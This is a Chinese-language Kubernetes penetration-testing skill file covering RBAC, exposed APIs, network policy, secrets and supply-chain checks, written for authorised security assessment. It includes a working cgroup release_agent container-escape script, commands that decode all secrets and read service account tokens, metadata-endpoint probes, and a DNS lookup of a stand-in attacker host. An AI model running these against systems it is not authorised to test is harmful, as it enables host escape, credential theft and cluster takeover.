---
name: kubernetes
description: Kubernetes 集群安全测试：RBAC、API 暴露、容器逃逸、网络策略、密钥及供应链安全
---

# Kubernetes 安全测试（Kubernetes Security Testing）

Kubernetes 集群通过其 API 服务器、kubelet、etcd 和工作负载配置暴露了广泛的攻击面。RBAC、网络策略和容器安全上下文中的常见错误配置经常导致权限提升、横向移动和集群接管。本 skill 涵盖直接集群访问场景。如需基于 SSRF 的 Kubernetes 访问，参见 ssrf skill。

## 攻击面

**范围**
- Kubernetes API 服务器（通常端口 6443 或 443）
- Kubelet API（端口 10250 已认证，端口 10255 已弃用只读）
- etcd（端口 2379/2380，存储包括密钥在内的所有集群状态）
- 从 Pod 可访问的云提供商元数据端点
- 容器运行时（containerd、CRI-O）通过套接字访问
- 服务网格 sidecar 和入口控制器

**入口点**
- 暴露的 API 服务器具有弱认证或匿名认证
- 已入侵的 Pod 带有挂载的服务账户令牌
- 具有集群凭据的 CI/CD 运行器（kubeconfig 文件、IRSA 令牌）
- 暴露的管理 UI（Kubernetes Dashboard、Rancher、ArgoCD）
- 通过 SSH、云实例元数据或容器逃逸实现的节点级访问

**认证方法**
- 服务账户令牌（挂载在 `/var/run/secrets/kubernetes.io/serviceaccount/token`）
- 客户端证书（kubeconfig 文件，常出现在 CI/CD 配置、home 目录、云存储中）
- OIDC 令牌、webhook 令牌、云提供商 IAM 到 K8s 映射（EKS IRSA、GKE Workload Identity）
- 匿名访问（默认启用；未认证请求变为 `system:anonymous` / `system:unauthenticated`，仅具有显式绑定的 RBAC 权限）

## 关键漏洞

### RBAC 配置错误

- ClusterRole/Role 绑定中的通配符动词或资源：`verbs: ["*"]`、`resources: ["*"]`
- `cluster-admin` 绑定到不需要它的服务账户
- 在不需要 API 访问时 Pod 运行 `automountServiceAccountToken: true`（默认值）
- `system:anonymous` 或 `system:unauthenticated` 组绑定到宽松的角色
- 授予 `escalate`、`bind` 或 `impersonate` 动词的角色

**测试：**
```
kubectl auth can-i --list
kubectl auth can-i create pods --as=system:serviceaccount:default:default
kubectl get clusterrolebindings -o json | jq '.items[] | select(.subjects[]?.name == "system:anonymous")'
```

### 暴露的 API

- API 服务器启用 `--anonymous-auth=true` 且匿名用户 RBAC 权限宽松
- Kubelet 只读端口 10255 提供 `/pods`、`/spec`、`/stats`
- etcd 无客户端证书认证：`etcdctl get / --prefix --keys-only`
- Kubernetes Dashboard 启用跳过登录或使用默认令牌
- 泄漏内部状态的指标端点（`/metrics`、`/debug/pprof`）

**测试：**
```
curl -sk https://<api-server>:6443/api/v1/namespaces
curl -s http://<node-ip>:10255/pods
curl -s http://<node-ip>:10255/metrics
```

### 容器逃逸

- `privileged: true` 在 securityContext 中授予所有 Linux 能力和设备访问
- `hostPID: true` 允许对宿主机进程的 `/proc` 访问，通过 `nsenter` 进入宿主机命名空间
- `hostNetwork: true` 将 Pod 置于宿主机网络栈上
- 挂载的 Docker/containerd 套接字（`/var/run/docker.sock`、`/run/containerd/containerd.sock`）
- `CAP_SYS_ADMIN` + 无限制的 AppArmor 允许通过 cgroup release_agent 实现挂载命名空间逃逸
- 对 `/`、`/etc` 或 `/var/run` 的可写 `hostPath` 挂载

**测试：**
```
# 检查是否以特权模式运行
cat /proc/1/status | grep -i cap
# 通过 hostPID 列出宿主机进程
ls /proc/*/cmdline 2>/dev/null | head -20
# 检查已挂载的套接字
ls -la /var/run/docker.sock /run/containerd/containerd.sock 2>/dev/null
# cgroup v1 release_agent 逃逸（特权 + CAP_SYS_ADMIN）
mkdir /tmp/cgrp && mount -t cgroup -o rdma cgroup /tmp/cgrp && mkdir /tmp/cgrp/x
echo 1 > /tmp/cgrp/x/notify_on_release
host_path=$(sed -n 's/.*upperdir=\([^,]*\).*/\1/p' /etc/mtab)
echo "$host_path/exploit.sh" > /tmp/cgrp/release_agent
echo '#!/bin/sh' > /exploit.sh && echo "ps aux > $host_path/out" >> /exploit.sh && chmod +x /exploit.sh
sh -c 'echo $$ > /tmp/cgrp/x/cgroup.procs'
```

### 网络策略缺口

- 没有 NetworkPolicy 对象意味着默认允许所有 Pod 间通信
- 缺少出口策略，允许 Pod 访问云元数据、外部 C2 或内部服务
- 按命名空间标签选择但未考虑标签抢占的策略
- DNS（端口 53 UDP/TCP）通常从出口规则中豁免，允许 DNS 隧道

**测试：**
```
kubectl get networkpolicies --all-namespaces
# 从 Pod 内部，测试横向可达性
curl -s http://<other-pod-ip>:<port>/
curl -s http://169.254.169.254/latest/meta-data/
nslookup attacker.com
```

### 密钥管理问题

- 密钥以 base64 存储在 etcd 中（默认未加密存储）
- 通过环境变量注入的密钥（在 `/proc/*/environ`、`docker inspect`、崩溃转储中可见）
- 包含凭据、API 密钥、连接字符串的 ConfigMap
- 自动挂载到从不调用 API 的 Pod 中的服务账户令牌
- 包含完整 Helm chart 值（含凭据）的 Helm release secrets

**测试：**
```
kubectl get secrets --all-namespaces -o json | jq '.items[].metadata.name'
kubectl get secret <name> -o json | jq '.data | map_values(@base64d)'
env | grep -iE 'password|key|token|secret|credential'
cat /var/run/secrets/kubernetes.io/serviceaccount/token
```

### 工作负载配置错误

- 容器以 root 身份运行（`runAsUser: 0` 或未设置 securityContext）
- 缺少 `readOnlyRootFilesystem: true`
- 无资源限制（启用资源耗尽攻击，吵闹邻居 DoS）
- `allowPrivilegeEscalation: true`（默认开启）
- 缺少 `seccompProfile` 或 AppArmor 注解

**测试：**
```
kubectl get pods -o json | jq '.items[].spec.containers[].securityContext'
kubectl get pods -o json | jq '.items[] | select(.spec.containers[].securityContext.privileged == true) | .metadata.name'
```

### 供应链风险

- 从公共仓库拉取未使用摘要固定的镜像（`:latest` 标签是可变的）
- 无镜像签名或准入策略（Kyverno、OPA Gatekeeper、Sigstore）
- 拉取不可信镜像的 Init 容器或 sidecar 注入器
- 来自未验证仓库的 Helm chart 带有安装后钩子
- 具有广泛集群访问权限且无镜像扫描的 CI/CD 流水线

**测试：**
```
kubectl get pods -o json | jq '.items[].spec.containers[].image' | grep -v '@sha256'
kubectl get pods -o json | jq '.items[].spec.containers[].image' | grep ':latest'
```

## 绕过技术

**令牌重用**
- 一个 Pod 的服务账户令牌可以访问该 SA 有权限的任何 API 对象
- CI/CD 系统的令牌通常具有广泛访问权限（部署、创建、删除）
- 过期的令牌如果令牌验证配置错误可能仍能工作

**标签操纵**
- 如果 RBAC 或 NetworkPolicy 按标签选择，且攻击者可以设置其 Pod 上的标签，他们可以绕过限制
- 如果攻击者拥有命名空间的 `update` 权限，可用于准入控制的命名空间标签可被操纵

**准入 Webhook 绕过**
- Dry-run 请求绕过变更 webhook
- 某些 webhook 仅检查特定 API 组，其他组不受保护
- 配置为 `failurePolicy: Ignore` 的 webhook 失败会静默绕过验证

**Kubelet 直接访问**
- 端口 10250 上的 kubelet API 独立于 API 服务器接受命令
- 如果你能到达节点的 kubelet，你可以 exec 进入该节点上的任何 Pod
- 匿名 kubelet 访问：`curl -sk https://<node>:10250/runningpods/`

## 测试方法论

1. **枚举访问权限**——确定当前认证上下文：`kubectl auth whoami`、`kubectl auth can-i --list`
2. **映射集群**——列出命名空间、Pod、服务、节点及其标签：`kubectl get all -A`
3. **检查 RBAC**——审查 ClusterRoleBinding 和 RoleBinding 寻找过度宽松的授权
4. **探测 API**——从你的上下文测试 API 服务器、kubelet、etcd 和 Dashboard 的可达性
5. **检查工作负载**——检查 securityContext、hostPID/hostNetwork、卷挂载和镜像标签
6. **测试网络可达性**——从已入侵的 Pod 探测其他 Pod、服务、元数据端点和外部主机
7. **提取密钥**——枚举密钥、环境变量、挂载的令牌和 Helm release 值
8. **权限提升**——链式发现结果：SA 令牌 + 宽松 RBAC → 创建特权 Pod → 节点访问 → 集群管理员
9. **基准测试**——运行 `kube-bench` 进行 CIS 合规检查、`kubesec` 进行工作负载加固评分、`trivy` 进行镜像 CVE 扫描

## 验证

1. 证明访问超出预期范围（跨命名空间密钥读取、exec 进入其他团队的 Pod）
2. 展示从初始访问到提升权限的权限提升路径（SA 令牌 → cluster-admin）
3. 展示实际的凭据提取（令牌、kubeconfig）并验证其具有声称的访问级别
4. 对于容器逃逸，展示宿主机文件系统读取或宿主机进程可见性，不进行破坏性操作
5. 通过显示成功的跨命名空间或元数据端点连接来确认 NetworkPolicy 缺口

## 误报判定

- `kubectl auth can-i` 对受准入控制器或 OPA 策略限制的服务账户返回 `yes`
- Kubelet 端口 10250 可达但返回 401/403（认证正常工作）
- 在使用默认拒绝 CNI（Calico GlobalNetworkPolicy）的命名空间中缺少 NetworkPolicy
- 服务账户令牌已挂载但未使用，且有准入控制器防止其滥用
- 使用 `:latest` 标签但从启用了不可变标签的私有仓库拉取镜像

## 影响

- 从单个配置错误的 RBAC 绑定或服务账户实现完全集群沦陷
- 通过 Pod 间通信在命名空间和工作负载间横向移动
- 通过从 Pod 访问元数据端点（AWS keys、GCP tokens、Azure MSI）实现云账户沦陷
- 通过被攻击的基础镜像或 Helm chart 钩子实现供应链攻击
- 从密钥、ConfigMap 和持久卷中窃取数据
- 通过无资源配额的集群中的资源耗尽实现拒绝服务

## 专家技巧

1. 在探测任何内容之前，先用 `kubectl auth can-i --list` 了解你的爆炸半径
2. 从任何被入侵的 Pod 出发，`/var/run/secrets/` 中的服务账户令牌是第一个支点
3. 尽早测试元数据端点——Pod 中的云凭据是通往集群管理员的最快路径
4. 检查 `kube-system` 命名空间访问——那里的控制器通常具有集群管理员等效权限
5. `kube-bench` 输出信息丰富，但突出了最重要的 CIS 基准失败项
6. 通过 cgroup release_agent 的容器逃逸需要 `CAP_SYS_ADMIN`（通过 `privileged: true` 或显式能力授予）加上宽松的 AppArmor/seccomp 限制
7. `kube-system` 中的 Helm release secrets（`sh.helm.release.v1.*`）通常包含 chart 值中的凭据
8. Pod 内部的 DNS 揭示服务名称：`dig +short SRV *.*.svc.cluster.local`
9. 测试 RBAC 时，尝试 `--as=` 模拟来检查其他服务账户可以做什么

## 总结

Kubernetes 安全故障通常是链式的：一个配置错误的角色绑定或缺失的网络策略允许横向移动，从而导致密钥提取，进而获得云凭据访问。测试链条而非单个发现。从你拥有的认证上下文开始，枚举它可到达的范围，并有条理地提升权限。